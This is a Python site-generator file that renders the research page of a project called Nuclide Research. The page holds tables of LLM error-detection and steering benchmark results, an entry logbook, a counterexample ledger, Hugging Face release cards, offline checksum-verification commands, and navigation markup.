            [("Phantom Silence/Hum/Static Traps (n = 30 vs 100 clean)", False), ("1.0000 AUROC (VPIN & base-vs-tiny scale gap)", True), ("Whisper-base 24/30 (80.0%) phantoms vs 0/30 on wav2vec2, moonshine, whisper-tiny (F19)", False)],
            [("Monotonic Acoustic Degradation Cliff", False), ("VPIN 0.044 (15 dB) -> 0.093 (5 dB) -> 0.347 (0 dB) -> 0.381 (AMI) -> 0.628 (traps)", True), ("At 0 dB SNR, CTC wav2vec2 WER 0.720 vs Whisper 0.137 (F20 asymmetry)", False)],
        ],
    )

    entry024_table = _render_table(
        ["Entry 024 Gauntlet (N = 200 Zero-Overlap HF)", "Measured Result", "Statistical Verification & Honest Limit"],
        [
            [("Zero-Logprob VPIN Error Detection", False), ("0.9119 Dense (ministral-3:8b) | 0.9359 Mamba-2 SSM (nemotron-3-nano:4b)", True), ("1.0000 AUROC on ARC-Challenge across both architectures", False)],
            [("Single-Pass 1 - Phi_4 vs Nature SE (MMLU-Pro)", False), ("0.7952 vs 0.6467 (+14.85 AUROC pts on 10-choice STEM)", True), ("H2 PASS; K = 4 Self-Consistency collapsed -21 items (F18)", False)],
            [("Mamba-2 SSM M8 vs Length-Matched Placebo", False), ("123/200 vs 113/200 Placebo (11:1) & 109/200 Base (20:6)", True), ("Holm-Bonferroni p = 0.0381 vs Placebo; p = 0.0468 vs Base; M7 124/200 at 77.5% silence", False)],
            [("Dense ministral-3:8b Combined M8", False), ("133/200 vs 128/200 Base & 130/200 Placebo", True), ("Not significant combined (p = 0.4244); M7 beat Placebo on hard_facts_150 (97 vs 87, p = 0.0213; F17)", False)],
            [("Gauntlet 4 TinyLlama LoRA v2 Over-Refusal Cure", False), ("False abstentions 61/100 -> 0/100; acc 6 -> 28/100 (vs 23 stock)", True), ("p < 1e-18; retains 15/16 unseen trap abstentions & 0/8 snowballs; published on HF Hub", False)],
        ],
    )

    entry023_table = _render_table(
        ["Error Detector (Entry 023, ministral-3:8b, N = 100)", "Combined AUROC", "Combined AURC", "TruthfulQA (50)", "MMLU (50)"],
        [
            [("GEM Cross-Family VPIN (0 target logprobs)", False), ("0.9688", True), ("0.0537", True), ("0.9618", True), ("0.9750", True)],
            [("White-Box Max-Softmax (1 - p1)", False), ("0.8656", True), ("0.0842", True), ("0.8368", True), ("0.8900", True)],
            [("GEM Single-Pass 1 - Phi_4 (K = 1)", False), ("0.8651", True), ("0.0843", True), ("0.8351", True), ("0.8900", True)],
            [("Anthropic P(True) (Kadavath et al., 2022)", False), ("0.7654", True), ("0.1207", True), ("0.7118", True), ("0.8050", True)],
            [("GEM White-Box A_tau (tau = 0.12)", False), ("0.7024", True), ("0.1779", True), ("0.6927", True), ("0.7100", True)],
            [("Nature 2024 Semantic Entropy (K = 4)", False), ("0.6917", True), ("0.2054", True), ("0.6363", True), ("0.7750", True)],
            [("Self-Consistency Disagreement (ICLR 2023, K = 4)", False), ("0.6912", True), ("0.2049", True), ("0.6398", True), ("0.7700", True)],
            [("GEM 0-Peer Seismograph (Entry 022, F13)", False), ("0.6587", True), ("0.1943", True), ("0.6701", True), ("0.6225", True)],
        ],
        num_cols={1, 2, 3, 4},
    )

    steering_table = _render_table(
        ["Verified Discovery", "Entry", "Scope", "Measured Outcome", "Test / Control"],
        [
            [("Cross-family steering on 26B", False), ("014", True), ("N = 300 hard", True), ("gemma4:26b 53.7% -> 70.7% (58:7, Brier -36.8%)", True), ("Exact McNemar p = 4.27e-11 vs 9:10 same-family control", False)],
            [("Closed-cloud steering (2 providers)", False), ("015, 017A", True), ("N = 270", True), ("Gemini 86.7% -> 96.7% (10:1); DeepSeek Pro 67.8% -> 90.0% (21:1)", True), ("Combined 32:2 (p = 6.94e-8); exposed F9 (23.0x odds)", False)],
            [("Zero-lineage transfer (5 vendors)", False), ("016, 017A", True), ("N = 450", True), ("Qwen3 15:0, Mistral 24:0, Mamba-2 18:0, Phi-4 12:0, Granite 12:0", True), ("81:0 combined; Holm p <= 0.0015 each at 50% silent", False)],
            [("Open-ended Python synthesis", False), ("017B", True), ("N = 60 (598 tests)", True), ("Naive dumps hurt 63.3% -> 55.0% (2:7); gated witness 65.0% (4:3)", True), ("Cross-cloud stereo AUROC 0.896 / 0.847 (p = 0.0002)", False)],
            [("Halbwachs synchronous verification", False), ("018", True), ("6-state kernel", True), ("0 violations across 10 pairs; 6 -> 3 deterministic quotient", True), ("SymPy P18.1-P18.3 zero residual", False)],
            [("Fake-entity stereo & snowball cut", False), ("010, 013", True), ("Free-form & 3-turn", True), ("Claim F1 0.602 -> 0.881 (24:1); snowballs cut 83.3%-100%", True), ("0.13 ms router CPU; 0.658 ms WAL cache; 10/10 tamper blocks", False)],
            [("FunctionGemma 270M & TinyLlama F16 LoRA", False), ("020-022", True), ("Held-out N = 24", True), ("GEM-8 24/24 (0/24 spillover); TinyLlama F16 LoRA 12:0 solo", True), ("Exact McNemar p = 0.000488; full GEM stack 24/24", False)],
        ],
    )

    tabbed_scorecards = (
        '<div data-bench-tabs>'
        '<div class="bench-tabs" role="tablist" aria-label="Benchmark scorecards">'
        '<button type="button" class="filter-pill is-active" role="tab" aria-selected="true" data-bench-tab="entry039">Entry 039 (Chimera Splicing, 200 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry038">Entry 038 (F40 Mitigation, Silicon &amp; RRR)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry037">Entry 037 (PTQ Cliffs, 1,080 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry036">Entry 036 (HF Safety Attestation, 450 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry035">Entry 035 (Hard-Boundary &amp; VPIN_canon, 380 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry034">Entry 034 (Gemini 4 Quartet, 342 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry033">Entry 033 (Gemini Helium Observer-Effect, 52+22)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry032">Entry 032/032B (NVIDIA garak 6-Model &amp; Neon, 276+34)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry031">Entry 031 (Layer-Band &amp; Phi_4 LoRA, 750 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry030">Entry 030 (Mid-Thought Preemption, 280 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry029">Entry 029 (Backdoor Vetting, 336 Runs)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry028">Entry 028 (TI EdgeAI, 18 Models)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry027">Entry 027 (Non-MCQ Free-Form N=100)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry026">Entry 026 (Gov &amp; Sci, 15 Models)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry025b">Entry 025 Track B (Vision N=200)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry025a">Entry 025 Track A (Voice N=200)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry024">Entry 024 (Dense vs SSM N=200)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="entry023">Entry 023 (HF Cross-Model N=100)</button>'
        '<button type="button" class="filter-pill" role="tab" aria-selected="false" data-bench-tab="steering">Entries 001-022 Summary</button>'
        "</div>"
        f'<div class="gem-panel" data-bench-panel="entry039">{_render_entry039_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry038" hidden>{_render_entry038_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry037" hidden>{_render_entry037_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry036" hidden>{_render_entry036_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry035" hidden>{_render_entry035_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry034" hidden>{_render_entry034_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry033" hidden>{_render_entry033_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry032" hidden>{_render_entry032_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry031" hidden>{_render_entry031_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry030" hidden>{_render_entry030_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry029" hidden>{_render_entry029_table()}<div class="cta-row mt-14"><a class="dm-outline-pill" href="{ctx.page("gem")}#security">Open GEM Security &amp; Interactive 5-Model Explorer {ARROW}</a></div></div>'
        f'<div class="gem-panel" data-bench-panel="entry028" hidden>{_render_entry028_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry027" hidden>{_render_entry027_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry026" hidden>{_render_entry026_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry025b" hidden>{_render_track_b_vision_table()}</div>'
        f'<div class="gem-panel" data-bench-panel="entry025a" hidden>{entry025_voice_table}</div>'
        f'<div class="gem-panel" data-bench-panel="entry024" hidden>{entry024_table}</div>'
        f'<div class="gem-panel" data-bench-panel="entry023" hidden>{entry023_table}</div>'
        f'<div class="gem-panel" data-bench-panel="steering" hidden>{steering_table}</div>'
        "</div>"
    )

    bench_reading_key = (
        '<div class="bench-reading-key" role="note" aria-label="How to read these benchmark scores">'
        '<div class="bench-key-item"><strong>AUROC (0.50 to 1.00)</strong><span>How reliably a detector separates model errors from correct answers. <code>1.00</code> is ideal separation; <code>0.50</code> is a random coin flip; below <code>0.50</code> means the signal inverted.</span></div>'
        '<div class="bench-key-item"><strong>Blind-Guess Rate (0% ideal)</strong><span>How often a model outputs a high-confidence answer on blank cameras, dead-lane static, or silent audio traps. Lower is safer; <code>0%</code> means zero phantom triggers.</span></div>'
        '<div class="bench-key-item"><strong>Verified Asterisk (*)</strong><span>Marks gains that pass strict Holm-Bonferroni multiple-testing control (<code>p &lt; 0.05</code>) against matched baselines. Every chart below links directly to its full sealed table.</span></div>'
        "</div>"
    )

    sec_benchmarks = band(
        "Benchmarks & Interactive Observatory",
        "Zero-overlap Hugging Face benchmarks across dense, Mamba-2 SSM, speech, non-clinical vision, scientific, TI EdgeAI ONNX, and Entry 029 backdoor vetting suites, each backed by sealed HTML tables.",
        bench_reading_key + chart_deck + tabbed_scorecards + _render_track_b_vision_block(),
        "benchmarks",
    )

    # Section 4: Logs (28 Expandable On-Site Entry Dossiers 001-028 + Counterexample Ledger F1-F28)
    ce_by_entry: dict[str, list[str]] = {}
    for cid, ce_eid, _cat, _title, _fail, _res in COUNTEREXAMPLES:
        ce_by_entry.setdefault(ce_eid, []).append(cid)

    rows = []
    for eid, title, date_str, grp, metric, rel_path in reversed(ENTRIES):
        summary_txt = ENTRY_SUMMARIES.get(eid, metric)
        bench_tab = ENTRY_BENCH_TAB.get(eid, "steering")
        ce_btns = "".join(
            f'<button type="button" class="model-jump-btn is-ce" data-jump-ce="{esc(cid)}">{esc(cid)}</button>'
            for cid in ce_by_entry.get(eid, [])
        )
        rows.append(
            f'<details class="dm-entry-dossier" data-entry-id="{esc(eid)}" data-entry-group="{esc(grp)}">'
            "<summary>"
            '<div class="dm-entry-head">'
            f'<span class="dm-entry-title">Entry {esc(eid)}: {esc(title)}</span>'
            '<span class="dm-entry-toggle">Inspect dossier +</span>'
            "</div>"
            f'<span class="dm-entry-metric">{esc(metric)}</span>'
            f'<span class="dm-entry-meta"><span>{esc(date_str)}</span><span>&middot;</span><span>{esc(grp)}</span></span>'
            "</summary>"
            '<div class="dm-entry-body">'
            f"<p>{esc(summary_txt)}</p>"
            f'<span class="dm-entry-file">Sealed record: <code>{esc(rel_path)}</code></span>'
            '<div class="dm-entry-actions">'
            f'<button type="button" class="model-jump-btn" data-jump-bench="{esc(bench_tab)}">View Benchmark Table</button>'
            f"{ce_btns}"
            f'<button type="button" class="model-jump-btn" data-copy-bib="{esc(eid)}">Copy BibTeX</button>'
            "</div>"
            "</div>"
            "</details>"
        )

    entries_block = (
        '<div id="entries-archive">'
        '<div class="dm-pub-head">'
        '<h3>Pre-Registered Logbook (38 Sealed Entries: 001-038)</h3>'
        '<div class="dm-pub-search-row">'
        f'<label class="sr-only" for="entries-search">Search {len(ENTRIES)} entries</label>'
        '<input id="entries-search" class="dm-clean-search" type="search" placeholder="Search entries...">'
        '<button type="button" id="entries-sort-btn" class="dm-outline-pill dm-sort-pill" data-sort-dir="desc">Newest first</button>'
        f'<span id="entries-count" class="dm-quiet-count" aria-live="polite">{len(ENTRIES)} of {len(ENTRIES)} entries</span>'
        "</div>"
        "</div>"
        '<div class="dm-pill-strip" role="group" aria-label="Filter entries by focus">'
        '<button type="button" class="filter-pill is-active" data-entry-filter="all" aria-pressed="true">All</button>'
        '<button type="button" class="filter-pill" data-entry-filter="foundations" aria-pressed="false">Foundations</button>'
        '<button type="button" class="filter-pill" data-entry-filter="steering" aria-pressed="false">Steering &amp; Cloud</button>'
        '<button type="button" class="filter-pill" data-entry-filter="graphs" aria-pressed="false">Program Graphs &amp; Proofs</button>'
        '<button type="button" class="filter-pill" data-entry-filter="benchmarks" aria-pressed="false">Edge &amp; Cross-Modal Benchmarks</button>'
        "</div>"
        f'<div id="entries-grid" class="dm-paper-list">{"".join(rows)}</div>'
        "</div>"
    )

    ce_cards = []
    for cid, entry_id, cat, title, failure, res in COUNTEREXAMPLES:
        ce_cards.append(
            f'<article class="ce-card" data-ce-id="{esc(cid)}" data-ce-cat="{esc(cat)}">'
            f'<div class="eq-card-head"><span class="atlas-code">{esc(cid)}</span>'
            f'<span class="tag-badge">Entry {esc(entry_id)}</span></div>'
            f"<h3>{esc(title)}</h3>"
            f"<p><strong>Failure mode:</strong> {esc(failure)}</p>"
            f'<p class="ce-res"><strong>Resolution / boundary:</strong> {esc(res)}</p>'
            "</article>"
        )

    ce_block = (
        '<div id="counterexamples-lab" class="mt-24">'
        f'<h3 id="ev-counterexamples">Counterexamples &amp; Honest Failure Modes ({len(COUNTEREXAMPLES)} Logged: F1-F42)</h3>'
        '<div class="filter-bar">'
        '<div class="filter-top">'
        f'<label class="sr-only" for="ce-search">Search {len(COUNTEREXAMPLES)} counterexamples</label>'
        '<input id="ce-search" class="text-input" type="search" placeholder="Search F1 to F42...">'
        f'<span id="ce-count" class="filter-count" aria-live="polite">{len(COUNTEREXAMPLES)} of {len(COUNTEREXAMPLES)} counterexamples</span>'
        "</div>"
        '<div class="filter-pills" role="group" aria-label="Filter counterexamples by category">'
        '<button type="button" class="filter-pill is-active" data-ce-filter="all" aria-pressed="true">All</button>'
        '<button type="button" class="filter-pill" data-ce-filter="routing" aria-pressed="false">Routing &amp; Weighting</button>'
        '<button type="button" class="filter-pill" data-ce-filter="cloud" aria-pressed="false">Cloud Thinking</button>'
        '<button type="button" class="filter-pill" data-ce-filter="quantization" aria-pressed="false">Quantization &amp; Hallucination</button>'
        '<button type="button" class="filter-pill" data-ce-filter="benchmarks" aria-pressed="false">Benchmarks &amp; Cross-Modal</button>'
        "</div>"
        "</div>"
        f'<div class="ce-grid">{"".join(ce_cards)}</div>'
        "</div>"
    )

    sec_logs = band(
        "Pre-Registered Logbook & Counterexample Ledger",
        "Every chronological entry (001-039) and every falsified hypothesis or failure mode (F1-F42) stays in the permanent public record.",
        entries_block + ce_block,
        "logs",
    )

    # Section 5: Next Frontier Roadmap, Hugging Face Hub & 1-Command Reproduction
    frontier_strip = (
        '<div class="rule3-strip">'
        '<article class="rule3-card accent-blue">'
        '<span class="rule3-kicker">Next Frontier · 01</span>'
        "<h3>Indie HF Creator Dossiers</h3>"
        "<p>Expanding the Community Registry beyond the 5 sealed Entry 026 indie checkpoints with collaborative GEM probability-optics dossiers for smaller open-weight model builders.</p>"
        "</article>"
        '<article class="rule3-card accent-black">'
        '<span class="rule3-kicker">Verified Complete · Entry 027</span>'
        "<h3>Non-MCQ GSM8K &amp; HumanEval (Check 5/5)</h3>"
        "<p>Zero target logprobs (SHA-384 0823ddad...): VPIN hit 0.9182 AUROC (1.0000 GSM8K, 0.8509 HumanEval, 3/4 Holm PASS), while M7 NO_TRADE beat Placebo 93 vs 86/100 (7:0, p = 0.0156; F28).</p>"
        "</article>"
        '<article class="rule3-card accent-pink">'
        '<span class="rule3-kicker">Verified Complete · Entry 029</span>'
        "<h3>Open-Weight Fine-Tune Backdoor Vetting</h3>"
        "<p>336 runs (SHA-384 a1075d60...): Layer 1 caught zero-weight poison at 0 tokens (11 CRIT), Tool VPIN hit 1.0000 AUROC (9/9 secret nonces), and Layer 4 blocked 61/61 shells (F29-F30).</p>"
        "</article>"
        "</div>"
    )

    hub_cards = '<div class="grid-3 mt-24">' + "".join([
        card(
            "Frontal-Lobe/operational-metacognition-evals",
            "Sealed evaluation manifests and receipts across Entries 023-038 (TruthfulQA, MMLU-Pro, GSM8K, HumanEval, ASR, Vision, TI EdgeAI ONNX, Backdoor Vetting, and PTQ Cliffs).",
            f'<a class="editorial-link" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Included in Licensed Bundle {ARROW}</a>',
            featured=True,
            code="Licensed Eval Suite",
            accent="blue",
        ),
        card(
            "Frontal-Lobe/bicameral-os-qwen25-05b-lora",
            "2.17 MB F16 LoRA (SHA-384 3cb685a8) holding 99.996% alignment and lifting valid OS syntax from 0% to 100% behind our 0.38 us C gate. Ships in signed GEM Pro packs.",
            f'<a class="editorial-link" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Included in GEM Pro Pack {ARROW}</a>',
            featured=True,
            code="Pro Pack · 2.17 MB",
            accent="black",
        ),
        card(
            "Frontal-Lobe/gem-tinyllama-1.1b-overrefusal-cure-gguf",
            "Mixed-precision Q4_0 + F16 LoRA v2 cutting unseen MCQ over-refusal from 61/100 to 0/100 (p < 1e-18) while keeping 15/16 trap abstentions. Ships in signed GEM Pro packs.",
            f'<a class="editorial-link" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Included in GEM Pro Pack {ARROW}</a>',
            featured=True,
            code="Pro Pack · F16 LoRA",
            accent="pink",
        ),
    ]) + "</div>"

    repro_block = (
        "<p>Every table, exact McNemar p-value, synchronous-observer receipt, and 79 SymPy proofs recompute offline inside licensed GEM Pro and Enterprise verification bundles (<code>SHA384SUMS.bundle.txt</code>, zero cloud calls):</p>"
        + _cmd_bar("sha384sum -c SHA384SUMS.bundle.txt && gem-dashboard license status --json && gem-dashboard audit")
        + _cmd_bar("gem-dashboard pro-pack verify gem-pro-security-2027.01.gempack --json && gem-dashboard pro-pack list --json")
        + _cmd_bar("gem-dashboard audit-pack --pdf executive_audit_report.pdf --sarif audit_findings.sarif.json")
    )

    omr_archive_table = _render_table(
        ["OMR Collection", "Grounded Repository Path", "Scope & Verification Summary"],
        [
            [("Manuscript & Proofs", False), ("paper/paper.tex · paper/verify_proof_packet.py", True), ("LaTeX manuscript source, v1.4.0 PDF, and 19 manuscript theorems plus 21 SymPy proof scripts (79 theorems)", False)],
            [("Technical Report", False), ("report/operational_metacognition_and_epistemic_re_v2.pdf", True), ("Technical v2 PDF report accompanying Entries 001-028", False)],
            [("Experiments (21 Runs)", False), ("experiments/ · experiments/entry039_chimera_splicing", True), ("21 self-contained directories incl. Entry 039 Chimera Splicing, Entry 038 F40 Mitigation, Entry 037 PTQ Cliffs, Entry 036 HF Attest, and C99 bandpass", False)],
            [("Benchmark Suites (19 JSONL)", False), ("benchmarks/ · scripts/record_scientific_test_run.py", True), ("19 JSONL suites including external_gsm8k_50_v1.jsonl & external_humaneval_50_v1.jsonl plus test recorder", False)],
            [("Core Docs & Governance", False), ("DATA_DICTIONARY.md · TIMELINE.md · STORYBOARD.md · REPRODUCE.md · CONSTITUTION.md · CITATION.cff", True), ("Pre-registration timeline, field dictionary, 15-model field guide, TI fix packet, and constitutional invariants", False)],
            [("Scorecards, Figures & Captures", False), ("media/entry027_*.svg · figures/entry036_*.png · figures/entry037_*.png · media/captures/README.md", True), ("Entry 027-038 SVG/PNG scorecards, Halbwachs diagrams, 3 math GIF animations, and 10 MP4 + 50 PNG captures", False)],
        ],
    )
    omr_archive_drawer = dm_drawer(
        "Complete OMR Archive Index, Benchmark Suites & Proof Packets",
        "<p>Grounded file index across <code>Operational-Metacognition-Research</code> (<code>zoe-mode v2.7.0</code>: 57 test suites; <code>v2.24.0</code> site ledger). Recompute every receipt locally using the offline CLI commands above, or jump straight to the on-site readers and benchmark tables below:</p>"
        + omr_archive_table
        + '<div class="cta-row mt-14">'
        '<a class="dm-outline-pill" href="#sec-paper-reader">Read Paper &amp; 79 Proofs</a>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry039">Entry 039 Chimera Splicing</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry038">Entry 038 F40 Mitigation</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry037">Entry 037 PTQ Cliffs</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry036">Entry 036 HF Safety Attestation</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry035">Entry 035 Hard-Boundary &amp; VPIN_canon</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry034">Entry 034 Gemini 4 Quartet</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry033">Entry 033 Helium Observer-Effect</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry031">Entry 031 Layer-Band LoRA</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry029">Entry 029 Backdoor Vet</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry028">Entry 028 TI EdgeAI</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry027">Entry 027 Non-MCQ</button>'
        '<button type="button" class="dm-outline-pill" data-jump-bench="entry026">Entry 026 Gov &amp; Sci</button>'
        '<a class="dm-outline-pill" href="#entries-archive">38 Entry Dossiers</a>'
        '<a class="dm-outline-pill" href="#ev-counterexamples">Counterexamples (41)</a>'
        f'<a class="dm-outline-pill" href="mailto:{CONTACT_NICHOLAS}">Email Research</a>'
        "</div>",
        meta="zoe-mode v2.7.0 · 19 Suites · 20 Experiments",
        hid="omr-archive",
    )

    governance_html = '<div class="grid-3 mt-24">' + "".join([
        card("Pre-Registered & SHA-384 Sealed", "Hypotheses, frozen thresholds (tau = 0.12), and model rosters commit to git before execution; failed arms and 42 counterexamples (F1-F42) remain public.", code="Reproducibility", accent="blue"),
        card("Exact Failure Boundaries", "Raw weights of closed APIs remain non-identifiable (Theorem 1, gamma_ID = 0). Gates measure and recommend without modifying target weights or taking autonomous actions.", code="measurement != action", accent="black"),
        card("Research Scope & Commercial Portal", f'Published papers and proofs stay public with zero external CDNs and strict non-clinical invariants. GEM Pro licensing and 48-Hour Audits live at <a class="editorial-link" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">buy.nuclide-research.com</a>.', code="Scope", accent="pink"),
    ]) + "</div>"

    sec_repro = band(
        "Next Frontier & Reproduction",
        "Verified Entry 027 & Entry 029 milestones, Frontal-Lobe Hugging Face Hub releases, and complete SHA-384 verification.",
        frontier_strip + hub_cards + '<div class="mt-24">' + repro_block + "</div>" + omr_archive_drawer + governance_html + '<div class="mt-24">' + render_geo_faq_band("research") + "</div>",
        "res-repro",
    )

    sec_field_guide = _render_field_guide_section()
    sec_how_it_works = _render_how_it_works_section()

    overview_html = "\n".join([sec_breakthroughs, sec_publications, sec_how_it_works])
    benchmarks_html = "\n".join([sec_benchmarks, sec_field_guide, sec_categories])
    ledger_html = "\n".join([sec_logs, sec_repro])

    return _wrap_subpage_categories(
        "Research",
        "research",
        hero,
        [
            ("overview", "Overview", "blue", overview_html),
            ("benchmarks", "Benchmarks", "pink", benchmarks_html),
            ("ledger", "Ledger", "black", ledger_html),
        ],
    )


BODIES = {
    "home": body_home,
    "research": body_research,
    "gem": body_gem,
}


def header(ctx: Ctx, active_nav: str) -> str:
    links = []
    for nav_slug, label in NAV_ITEMS:
        cur = ' aria-current="page"' if nav_slug == active_nav else ""
        links.append(f'        <a href="{ctx.page(nav_slug)}"{cur}>{esc(label)}</a>')

    toggle_svg = (
        '<svg class="nav-toggle-svg" viewBox="0 0 18 18" width="16" height="16" fill="none" '
        'aria-hidden="true" focusable="false" xmlns="http://www.w3.org/2000/svg">'
        '<line class="nav-line nav-line-top" x1="2.5" y1="5" x2="15.5" y2="5" stroke="currentColor" stroke-width="1.5" stroke-linecap="round"/>'
        '<line class="nav-line nav-line-mid" x1="2.5" y1="9" x2="15.5" y2="9" stroke="currentColor" stroke-width="1.5" stroke-linecap="round"/>'
        '<line class="nav-line nav-line-bot" x1="2.5" y1="13" x2="15.5" y2="13" stroke="currentColor" stroke-width="1.5" stroke-linecap="round"/>'
        "</svg>"
    )

    eco_items = [
        ("GEM", "AI, Enterprise & Federal Band 14 Workbench", ctx.page("home"), False),
        ("Features & Install", "Workspace, Band 14 Security, 36 Apps & OS Downloads", ctx.page("gem"), False),
        ("Benchmarks & Proofs", "47 papers, 62 models (NOAA/NASA/TI) & 79 proofs", ctx.page("research"), False),
    ]
    res_prefix = "" if active_nav == "research" else ctx.page("research")
    gem_prefix = "" if active_nav == "gem" else ctx.page("gem")
    drawer_groups = [
        (
            "gem",
            "GEM Features",
            [
                ("Workspace: 3-Column Tour, 36 Apps & Comms v2", f"{gem_prefix}#workspace", False),
                ("Security: Enterprise Air-Gap, Band 14 & Backdoors", f"{gem_prefix}#security", False),
                ("Install: Offline Ed25519, USB Kits & 78 CLI", f"{gem_prefix}#install", False),
            ],
        ),
        (
            "research",
            "Benchmarks & Proofs",
            [
                ("Overview: 47 Papers, 76 Proofs & Technical Primer", f"{res_prefix}#overview", False),
                ("Benchmarks: Charts, NOAA/NASA/TI Guide & 62 Models", f"{res_prefix}#benchmarks", False),
                ("Ledger: 39 Entry Dossiers, F1-F42 & Reproduce", f"{res_prefix}#ledger", False),
            ],
        ),
    ]
    drawer_tail_action = (
        f'        <a class="nav-drawer-action" href="mailto:{CONTACT_NICHOLAS}"><span>Contact Research</span>'
        f'<span class="nav-drawer-badge" aria-hidden="true">{_dm_footer_icon("doc")}</span></a>\n'
    )
    eco_html = "".join(
        f'<a class="eco-item" href="{esc(href)}"'
        + (' target="_blank" rel="noopener noreferrer"' if is_ext else "")
        + f"><strong>{esc(name)}</strong><span>{esc(desc)}</span></a>"
        for name, desc, href, is_ext in eco_items
    )
    drawer_rows_html = []
    for gkey, glabel, glinks in drawer_groups:
        sub_html = "".join(
            f'<a href="{esc(href)}"'
            + (' target="_blank" rel="noopener noreferrer"' if is_ext else "")
            + f">{esc(lbl)}</a>"
            for lbl, href, is_ext in glinks
        )
        drawer_rows_html.append(
            '<div class="nav-drawer-group">'
            f'<button type="button" class="nav-drawer-row" data-drawer-acc="{esc(gkey)}" aria-expanded="false" aria-controls="drawer-sub-{esc(gkey)}">'
            f"<span>{esc(glabel)}</span>"
            f'<span class="nav-drawer-chev" aria-hidden="true">{_dm_chevron_svg(12)}</span>'
            "</button>"
            f'<div class="nav-drawer-sub" id="drawer-sub-{esc(gkey)}" hidden>{sub_html}</div>'
            "</div>"
        )

    return (
        '<header class="site-header">\n'
        '  <div class="header-inner">\n'
        '    <div class="header-left">\n'
        f'      <button type="button" class="nav-toggle" data-nav-toggle aria-expanded="false" aria-controls="site-nav-drawer" aria-label="Toggle navigation">{toggle_svg}</button>\n'
        f'      <a class="brand-mark" href="{ctx.page("home")}">{_gem_logo_svg(20)}<span>Nuclide Research <span class="brand-bars"><span class="motto-blue">|</span><span class="motto-black">|</span><span class="motto-pink">|</span></span></span></a>\n'
        f'      <button type="button" class="eco-toggle" data-eco-toggle aria-expanded="false" aria-controls="eco-switcher-menu" aria-label="Switch Nuclide Research resource">{_dm_chevron_svg(11)}</button>\n'
        "    </div>\n"
        '    <nav class="site-nav" aria-label="Primary">\n'
        + "\n".join(links)
        + "\n    </nav>\n"
        "  </div>\n"
        '  <div class="eco-popover" id="eco-switcher-menu" data-eco-menu role="menu" hidden>\n'
        f"    {eco_html}\n"
        "  </div>\n"
        '  <div class="nav-drawer" id="site-nav-drawer" data-nav-drawer hidden>\n'
        '    <div class="nav-drawer-inner">\n'
        f'      <div class="nav-drawer-groups">{"".join(drawer_rows_html)}</div>\n'
        '      <hr class="nav-drawer-rule">\n'
        '      <div class="nav-drawer-actions">\n'
        f'        <a class="nav-drawer-action" href="{ctx.page("gem")}"><span>GEM</span></a>\n'
        + drawer_tail_action
        + "      </div>\n"
        "    </div>\n"
        "  </div>\n"
        "</header>"
    )


def footer(ctx: Ctx, slug: str = "home") -> str:
    if slug == "research":
        gem_links = [
            ("grid", "Workspace", f'{ctx.page("gem")}#workspace', False),
            ("alert", "Security (gem-dashboard vet)", f'{ctx.page("gem")}#security', False),
            ("doc", "Install & 78 CLI", f'{ctx.page("gem")}#install', False),
        ]
        res_links = [
            ("doc", "Overview & 47 Papers", "#overview", False),
            ("bars", "Benchmarks & 62 Models", "#benchmarks", False),
            ("ring", "Ledger (39 Entries & F1-F42)", "#ledger", False),
        ]
        learn_links = [
            ("Papers Library (47 PDFs)", f"{PAPERS_HUB}/", True),
            ("Model Registry (62)", "#model-registry", False),
            ("Field Guide (25 Models)", "#sec-field-guide", False),
            ("Complete Archive Index", "#sec-omr-archive", False),
            ("GEM Pro & 48h Audit Sprints", BUY_PORTAL, True),
